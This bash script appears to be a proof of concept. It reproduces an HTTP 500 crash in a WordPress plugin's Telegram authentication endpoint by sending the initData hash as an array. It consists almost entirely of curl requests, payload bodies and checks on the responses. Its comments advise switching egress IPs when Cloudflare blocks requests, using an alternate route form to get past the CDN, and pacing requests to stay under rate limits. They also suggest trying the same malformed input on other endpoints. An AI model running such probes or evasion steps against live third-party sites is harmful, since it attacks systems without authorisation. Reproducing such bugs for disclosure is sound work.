#!/usr/bin/env bash
# ============================================================================
# buycard-vp /v2/auth/telegram：initData 内 hash 为数组 → 未捕获 TypeError → HTTP 500
# 定性：输入类型未校验 + 未捕获异常（错误处理缺陷）；非验签绕过，零 token / 零堆栈
# ============================================================================
# 前置条件
#  1) 无需任何凭据（无 Cookie / Authorization / Telegram initData）
#  2) 出口必须能在目标上拿到 200 窗口。全站被 Cloudflare 403 "Attention Required"
#     （约 5.6KB HTML）时换出口，否则全部阴性作废
#  3) 路径形态：/wp-json/... 在主路径被 CF 打 520，必须用
#        /?x=1&rest_route=/buycard-vp/v2/auth/telegram
#     （x=1 只是无害占位参数，作用是切到 REST 查询参数路由）
#  4) 串行 >=6s 一发；每 6 条夹一次阳性对照，防止把 CF 限速/封禁当成 500
#
# 判据（必须同时成立才算复现）
#   阳性对照  GET  /?x=1&rest_route=/buycard-vp/v1/home/picks  → 200 / ~1576B / application/json
#   标量对照  POST /v2/auth/telegram  init_data="auth_date=...&hash=<64hex>[&hash=<64hex>]"
#             → 401 / ~91B  {"code":"invalid_hash","message":"initData hash verification failed",...}
#   命中      POST /v2/auth/telegram  init_data="auth_date=...&hash[]=<64hex>&hash[]=<64hex>"
#             → 500 / ~285B {"code":"internal_server_error","message":"<p>There has been a critical error on this website.</p>...","data":{"status":500}}
#   嵌套形态  init_data="auth_date=...&hash[hash]=<64hex>"     → 500 / ~285B（同上）
#   反向对照  init_data 传 object/array/number/true            → 400 / ~280B rest_invalid_param（init_data is not of type string.）
#             init_data 缺省 / null                            → 400 / ~127B rest_missing_callback_param
#             init_data="hash="                                → 401 / ~82B  invalid_hash（Missing hash in initData）
#
# 失败常见原因
#  - 用了 /wp-json/ 形态 → CF 520 或 HTML 挑战页，看不到 WP 的 401/500
#  - 出口被 CF 403 → 所有请求变 "Attention Required" 5.6KB，先跑 gate
#  - 500 body 含 __CF$cv$params 或 "Attention Required" → CF 合成页，不是 PHP 致命错误，结论不成立
#  - 500 响应带 Set-Cookie / token 字段 → 是另一条分支，需重新定性
#  - 站点已修（hash 数组回落 401 invalid_hash）→ 本条不再成立
#
# 影响边界
#  - 该 500 分支零 token、零 Set-Cookie、零堆栈/路径/版本泄露（display_errors 关闭）
#  - 不构成 initData 验签绕过，不能用于获卡
#  - 同族线索（未逐条验证）：同库的 /buycard-vp/v2/auth/refresh、/buycard-growth/v1 可试同型 array 形态
# ============================================================================
set -u
T="${T:-https://<target>}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
EP="$T/?x=1&rest_route=/buycard-vp/v2/auth/telegram"
GATE="$T/?x=1&rest_route=/buycard-vp/v1/home/picks"
C=(curl -sk -m 30 -A "$UA")
A=$(printf 'a%.0s' $(seq 1 64))
B=$(printf 'b%.0s' $(seq 1 64))

post(){ # $1=label $2=json body
  local label="$1" body="$2"
  "${C[@]}" -X POST "$EP" -H 'Content-Type: application/json' -d "$body" \
    -o "resp_${label}.body" -D "resp_${label}.hdr" \
    -w "[$label] %{http_code} %{size_download} %{content_type}\n"
}

echo '== 0) 出口/链路阳性对照（必须 200，否则后面全是假阴性）=='
"${C[@]}" "$GATE" -o /dev/null -w '[gate] %{http_code} %{size_download}\n'
sleep 6

echo '== 1) 标量对照：hash 重复两次仍是标量 → 401 invalid_hash =='
post scalar "{\"init_data\":\"auth_date=1794270000&hash=$A&hash=$B\"}"
sleep 6

echo '== 2) 命中：hash[]= 数组 → 500 critical error =='
post hash_arr "{\"init_data\":\"auth_date=1794270000&hash[]=$A&hash[]=$B\"}"
sleep 6

echo '== 3) 命中：hash[hash]= 嵌套数组 → 500 =='
post hash_nest "{\"init_data\":\"auth_date=1794270000&hash[hash]=$A\"}"
sleep 6

echo '== 4) 反向对照：init_data 顶层传 object → 400 rest_invalid_param =='
echo '   （证明缺口在 init_data 内部解析出的 hash 值，不在顶层参数）'
post top_obj "{\"init_data\":{\"hash\":\"$A\",\"auth_date\":1794270000}}"
sleep 6

echo '== 5) 反向对照：init_data 缺省 → 400 rest_missing_callback_param =='
post missing '{}'
sleep 6

echo '== 6) 反向对照：init_data="hash=" → 401 invalid_hash（Missing hash in initData）=='
post empty_hash '{"init_data":"hash="}'

echo
echo '== 判读 =='
for f in resp_*.body; do
  printf '%-24s %8s  ' "$f" "$(wc -c <"$f")"
  head -c 120 "$f" | tr -d '\n'; echo
done
echo
echo '# 判据：hash_arr / hash_nest = 500 + internal_server_error + WordPress critical error 文案；'
echo '#       scalar = 401 invalid_hash；top_obj = 400 rest_invalid_param；missing = 400 rest_missing_callback_param'
echo '# 非 CF 合成的确认：500 体内无 __CF$cv$params / "Attention Required"，hdr 内 cf-cache-status: DYNAMIC'
echo '# 若 hash_arr 回 401/91B invalid_hash ⇒ 站点已修复（或出口异常），本条不成立'